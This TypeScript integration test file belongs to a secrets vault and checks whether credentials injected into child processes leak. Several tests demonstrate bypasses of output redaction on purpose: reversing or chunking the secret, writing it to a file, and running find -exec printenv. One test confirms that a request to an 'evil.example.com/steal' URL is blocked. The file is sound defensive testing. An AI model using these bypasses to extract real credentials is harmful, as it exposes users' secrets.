import { existsSync, readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { AuditEventType, ErrorCode } from "@harpoc/shared";
import { controlledPathDirs, resolveExecutable } from "@harpoc/core";
import { DirectClient } from "@harpoc/sdk";
import type { TestVault } from "./helpers/engine-factory.js";
import { tierRequired } from "./helpers/platform-tiers.js";
import {
  destroyRowVault,
  retireTemplate,
  vaultCopy,
  vaultTemplate,
} from "./helpers/vault-template.js";
import type { VaultTemplate } from "./helpers/vault-template.js";
import { expectAbsent, expectVaultError } from "@harpoc/test-utils";

/**
 * Process-execution context (thesis §4.5.2, §6.2 sec:attack-output-channel).
 *
 * These tests exercise the process-mediated injector end-to-end and, crucially,
 * characterize the output-channel leakage surface for invariant I2b: for each
 * mitigation the minimum attacker capability at which it is bypassable. Scenarios
 * that pass through a value document a residual bypass; they are evidence for the
 * capability-ladder analysis, not a defect.
 */

const PASSWORD = "integration-test-pw";
const SECRET = "sk-proc-secret-9f8e7d6c5b4a";
const NODE = process.execPath;

function procAction(script: string, extraArgs: string[] = []) {
  return {
    type: "process" as const,
    command: NODE,
    args: ["-e", script, ...extraArgs],
    env_var: "TOKEN",
  };
}

/** A binary Git for Windows ships under `usr\bin`, found from the git on the controlled PATH. */
function gitUsrBin(name: string): string | null {
  const git = resolveExecutable("git", controlledPathDirs());
  if (git === null) return null;
  let dir = dirname(git);
  for (let up = 0; up < 3; up++, dir = dirname(dir)) {
    const candidate = join(dir, "usr", "bin", name);
    if (existsSync(candidate)) return candidate;
  }
  return null;
}

/**
 * An exec wrapper with `-exec`: POSIX find; on win32 Git for Windows' GNU
 * find.exe — win32's bare `find` is System32's text filter, which has no -exec.
 */
const FIND = process.platform === "win32" ? gitUsrBin("find.exe") : "find";

/**
 * A non-interpreter binary that echoes an environment variable: coreutils'
 * printenv on POSIX; on win32 the MSYS build Git for Windows ships (where.exe
 * cannot print a variable, and cmd and powershell are interpreters).
 */
const PRINTENV =
  process.platform === "win32"
    ? gitUsrBin("printenv.exe")
    : resolveExecutable("printenv", controlledPathDirs());

// Every leg that exports the ssh-live tier ships git — on Windows with its
// usr\bin printenv.exe and find.exe, elsewhere beside coreutils and findutils —
// so a missing printenv or find fails such a leg instead of letting the ladder
// and collapse cases below skip silently.
it("ssh-live tier: required legs fail instead of skipping when printenv or find is unresolvable", () => {
  if ((PRINTENV === null || FIND === null) && tierRequired("ssh-live")) {
    throw new Error(
      'HARPOC_REQUIRE_PLATFORM_TESTS demands the "ssh-live" tier but no printenv or no find resolves',
    );
  }
});

describe("Process execution context (I2b / output-channel leakage)", () => {
  let template: VaultTemplate;
  let vault: TestVault;
  let handle: string;

  beforeAll(async () => {
    template = await vaultTemplate(PASSWORD);
  }, 120_000);

  afterAll(() => {
    retireTemplate(template);
  }, 60_000);

  beforeEach(async () => {
    vault = await vaultCopy(template);
    const created = await vault.engine.createSecret({
      name: "proc-key",
      type: "api_key",
      value: new Uint8Array(Buffer.from(SECRET, "utf8")),
    });
    handle = created.handle;
    // NODE is a known interpreter — the §4.5.3 gate requires the explicit
    // acknowledgement, making the ladder collapse a recorded policy decision.
    await vault.engine.setInjectionPolicy(
      handle,
      { url_allowlist: [], command_allowlist: [NODE], env_allowlist: [] },
      { acknowledge_interpreters: true },
    );
  });

  afterEach(async () => {
    await destroyRowVault(vault);
  });

  it("injects the credential and returns output (multi-interface: DirectClient)", async () => {
    const client = new DirectClient(vault.engine);
    const res = await client.useSecret(
      handle,
      procAction(`process.stdout.write(process.env.TOKEN ? "SET" : "UNSET")`),
    );
    if (res.type !== "process") throw new Error("expected process result");
    expect(res.exit_code).toBe(0);
    expect(res.stdout).toBe("SET");
  });

  it("I1: the credential never appears in the value returned to the caller", async () => {
    const res = await vault.engine.useSecret(handle, procAction(`process.stdout.write("done")`));
    expectAbsent(JSON.stringify(res), SECRET);
  });

  // --- Output sanitization: what it blocks (raises L1 -> L3) ----------------

  it("L1 blocked: a naive echo of the env var is redacted", async () => {
    const res = await vault.engine.useSecret(
      handle,
      procAction(`process.stdout.write(process.env.TOKEN)`),
    );
    if (res.type !== "process") throw new Error("expected process result");
    expectAbsent(res.stdout, SECRET);
    expect(res.stdout).toContain("[REDACTED]");
  });

  it("blocked: a base64 echo of the exact value is redacted", async () => {
    const res = await vault.engine.useSecret(
      handle,
      procAction(`process.stdout.write(Buffer.from(process.env.TOKEN).toString("base64"))`),
    );
    if (res.type !== "process") throw new Error("expected process result");
    expectAbsent(res.stdout, Buffer.from(SECRET, "utf8").toString("base64"));
  });

  // --- Output sanitization: documented residual bypasses (>= L3) ------------

  it("L3 residual: an arbitrary transform (reverse) passes through", async () => {
    const res = await vault.engine.useSecret(
      handle,
      procAction(`process.stdout.write([...process.env.TOKEN].reverse().join(""))`),
    );
    if (res.type !== "process") throw new Error("expected process result");
    expect(res.stdout).toBe([...SECRET].reverse().join(""));
  });

  it("L3 residual: character-by-character chunking passes through", async () => {
    const res = await vault.engine.useSecret(
      handle,
      procAction(`process.stdout.write([...process.env.TOKEN].join("."))`),
    );
    if (res.type !== "process") throw new Error("expected process result");
    expect(res.stdout).toContain([...SECRET].join("."));
  });

  it("L3-L4 residual: an indirect file write leaks via the filesystem channel", async () => {
    // Output sanitization covers stdout/stderr only. A spawned process can write
    // the credential to a file the agent later reads. Network isolation (§4.5.3
    // layer 4, network-isolation.test.ts) closes the child's OWN network egress;
    // this file channel remains a documented residual — the reader is the agent,
    // not the child, so no child-side control can close it.
    const leakPath = join(vault.tmpDir, "leak.txt");
    const res = await vault.engine.useSecret(
      handle,
      procAction(
        `import("node:fs").then((fs) => fs.writeFileSync(process.argv[1], process.env.TOKEN))`,
        [leakPath],
      ),
    );
    if (res.type !== "process") throw new Error("expected process result");
    expect(readFileSync(leakPath, "utf8")).toBe(SECRET);
  });

  // --- Command allowlisting (raises L3 -> L4) -------------------------------

  it("L4: command allowlisting denies a non-allowlisted binary", async () => {
    await vault.engine.setInjectionPolicy(handle, {
      url_allowlist: [],
      command_allowlist: ["some-other-binary"],
      env_allowlist: [],
    });
    await expect(
      vault.engine.useSecret(handle, procAction(`process.stdout.write("x")`)),
    ).rejects.toMatchObject({ code: ErrorCode.COMMAND_NOT_ALLOWED });
  });

  it("fail-safe: a secret with no command allowlist cannot be used in a process action", async () => {
    const created = await vault.engine.createSecret({
      name: "no-policy",
      type: "api_key",
      value: new Uint8Array(Buffer.from(SECRET, "utf8")),
    });
    await expect(
      vault.engine.useSecret(created.handle, procAction(`process.stdout.write("x")`)),
    ).rejects.toMatchObject({ code: ErrorCode.COMMAND_NOT_ALLOWED });
  });

  // The ladder proper — thesis 05's second allowlist composition. A
  // non-interpreter binary (printenv) takes no acknowledgement, runs with the
  // credential, and its echo comes back redacted. Skipped only where no
  // printenv resolves (the guard above).
  it.skipIf(PRINTENV === null)(
    "L4: an allowlisted non-interpreter binary runs with the credential and its echo is redacted",
    async () => {
      const printenv = PRINTENV as string;
      await vault.engine.setInjectionPolicy(handle, {
        url_allowlist: [],
        command_allowlist: [printenv],
        env_allowlist: [],
      });
      const res = await new DirectClient(vault.engine).useSecret(handle, {
        type: "process",
        command: printenv,
        args: ["TOKEN"],
        env_var: "TOKEN",
      });
      if (res.type !== "process") throw new Error("expected process result");
      expect(res.exit_code).toBe(0);
      expectAbsent(res.stdout, SECRET);
      expect(res.stdout.trim()).toBe("[REDACTED]");
      const [row] = vault.engine.queryAudit({ eventType: AuditEventType.SECRET_USE, limit: 1 });
      expect(row?.detail).toMatchObject({ context: "process", command: printenv, sanitized: true });
    },
  );

  // --- Interpreter acknowledgement (§4.5.3: the L3 -> L4 raise is conditional) ---

  it("§4.5.3: refuses to allowlist an interpreter without acknowledgement and audits the refusal", async () => {
    const created = await vault.engine.createSecret({
      name: "interp-gate",
      type: "api_key",
      value: new Uint8Array(Buffer.from(SECRET, "utf8")),
    });
    await expect(
      vault.engine.setInjectionPolicy(created.handle, {
        url_allowlist: [],
        command_allowlist: [NODE],
        env_allowlist: [],
      }),
    ).rejects.toMatchObject({ code: ErrorCode.INTERPRETER_NOT_ACKNOWLEDGED });

    // The allowlist stays empty, so the fail-safe deny still holds
    await expect(
      vault.engine.useSecret(created.handle, procAction(`process.stdout.write("x")`)),
    ).rejects.toMatchObject({ code: ErrorCode.COMMAND_NOT_ALLOWED });

    const refused = vault.engine.queryAudit({
      eventType: AuditEventType.POLICY_INTERPRETER_REFUSED,
    });
    expect(refused).toHaveLength(1);
    expect(refused[0]?.detail?.interpreters).toEqual([NODE]);
  });

  it("§4.5.3: the acknowledged interpreter addition is recorded in the audit trail", async () => {
    // beforeEach acknowledged NODE for `handle`
    const acked = vault.engine.queryAudit({
      eventType: AuditEventType.POLICY_INTERPRETER_ACKNOWLEDGED,
    });
    expect(acked).toHaveLength(1);
    expect(acked[0]?.detail?.interpreters).toEqual([NODE]);
  });

  // --- Exec wrappers (§4.5.3's second tier) ---------------------------------
  // `find` is an EXEC_WRAPPERS entry: `-exec` runs any program it names, so the
  // binary the allowlist admits hands the credential to one it never named.
  // Allowlisting it takes the interpreters' acknowledgement; acknowledged, the
  // ladder collapses — the residual thesis 04 names, demonstrated.

  it("§4.5.3: refuses to allowlist the exec wrapper find without acknowledgement and audits the refusal", async () => {
    const created = await vault.engine.createSecret({
      name: "wrapper-gate",
      type: "api_key",
      value: new Uint8Array(Buffer.from(SECRET, "utf8")),
    });
    await expectVaultError(
      () =>
        vault.engine.setInjectionPolicy(created.handle, {
          url_allowlist: [],
          command_allowlist: ["find"],
          env_allowlist: [],
        }),
      ErrorCode.INTERPRETER_NOT_ACKNOWLEDGED,
    );

    // The allowlist stays empty, so the fail-safe deny still holds
    await expectVaultError(
      () => vault.engine.useSecret(created.handle, procAction(`process.stdout.write("x")`)),
      ErrorCode.COMMAND_NOT_ALLOWED,
    );

    const refused = vault.engine.queryAudit({
      eventType: AuditEventType.POLICY_INTERPRETER_REFUSED,
    });
    expect(refused).toHaveLength(1);
    expect(refused[0]?.detail).toMatchObject({ interpreters: [], exec_wrappers: ["find"] });
  });

  // win32's bare `find` is System32's text filter; Git for Windows' GNU
  // `find.exe` under `usr\bin` has `-exec` — skipped only where find or printenv
  // does not resolve (Git for Windows ships both; see the printenv tier guard).
  it.skipIf(FIND === null || PRINTENV === null)(
    "residual: an acknowledged find -exec printenv collapses the ladder — the credential reaches the output, redacted in the result",
    async () => {
      const find = FIND as string;
      await vault.engine.setInjectionPolicy(
        handle,
        { url_allowlist: [], command_allowlist: [find], env_allowlist: [] },
        { acknowledge_interpreters: true },
      );
      const acked = vault.engine.queryAudit({
        eventType: AuditEventType.POLICY_INTERPRETER_ACKNOWLEDGED,
      });
      expect(acked).toHaveLength(2);
      const findAck = acked.find(
        (e) => Array.isArray(e.detail?.exec_wrappers) && e.detail.exec_wrappers.length > 0,
      );
      expect(findAck).toBeDefined();
      expect(findAck?.detail).toMatchObject({ interpreters: [], exec_wrappers: [find] });

      const res = await vault.engine.useSecret(handle, {
        type: "process",
        command: find,
        args: [vault.tmpDir, "-maxdepth", "0", "-exec", PRINTENV as string, "TOKEN", ";"],
        env_var: "TOKEN",
      });
      if (res.type !== "process") throw new Error("expected process result");
      expect(res.exit_code).toBe(0);
      expectAbsent(res.stdout, SECRET);
      expect(res.stdout.trim()).toBe("[REDACTED]");
      const [row] = vault.engine.queryAudit({ eventType: AuditEventType.SECRET_USE, limit: 1 });
      expect(row?.detail).toMatchObject({ context: "process", command: find, sanitized: true });
    },
  );

  it("clean environment: the child does not inherit the vault's process env", async () => {
    process.env.HARPOC_INTEG_MARKER = "LEAKED";
    try {
      const res = await vault.engine.useSecret(
        handle,
        procAction(`process.stdout.write(process.env.HARPOC_INTEG_MARKER ? "PRESENT" : "ABSENT")`),
      );
      if (res.type !== "process") throw new Error("expected process result");
      expect(res.stdout).toBe("ABSENT");
    } finally {
      Reflect.deleteProperty(process.env, "HARPOC_INTEG_MARKER");
    }
  });

  // --- URL allowlisting for the request-mediated path ----------------------

  it("URL allowlisting blocks a request-mediated injection to a non-allowlisted host", async () => {
    await vault.engine.setInjectionPolicy(handle, {
      url_allowlist: ["https://api.github.com/*"],
      command_allowlist: [],
      env_allowlist: [],
    });
    await expect(
      vault.engine.useSecret(handle, {
        type: "http",
        method: "GET",
        url: "https://evil.example.com/steal",
        injection: { type: "bearer" },
      }),
    ).rejects.toMatchObject({ code: ErrorCode.URL_NOT_ALLOWED });
  });

  it.runIf(process.platform === "win32")(
    "win32: the secret.use row names the spawn tier",
    async () => {
      const client = new DirectClient(vault.engine);
      await client.useSecret(handle, procAction("process.exit(0)"));
      const rows = vault.engine.queryAudit({
        eventType: AuditEventType.SECRET_USE,
        limit: 1,
      });
      expect(rows[0]?.detail).toMatchObject({
        context: "process",
        tree_kill: expect.stringMatching(/^(job|taskkill)$/),
      });
    },
  );

  it("the secret.use row carries strict_tree_exit when the policy demands it", async () => {
    await vault.engine.setInjectionPolicy(
      handle,
      { url_allowlist: [], command_allowlist: [NODE], env_allowlist: [], strict_tree_exit: true },
      { acknowledge_interpreters: true },
    );
    const client = new DirectClient(vault.engine);
    await client.useSecret(handle, procAction("process.exit(0)"));
    const rows = vault.engine.queryAudit({ eventType: AuditEventType.SECRET_USE, limit: 1 });
    expect(rows[0]?.detail).toMatchObject({ context: "process", strict_tree_exit: true });
    if (process.platform === "win32") expect(rows[0]?.detail).toMatchObject({ tree_kill: "job" });
  });
});
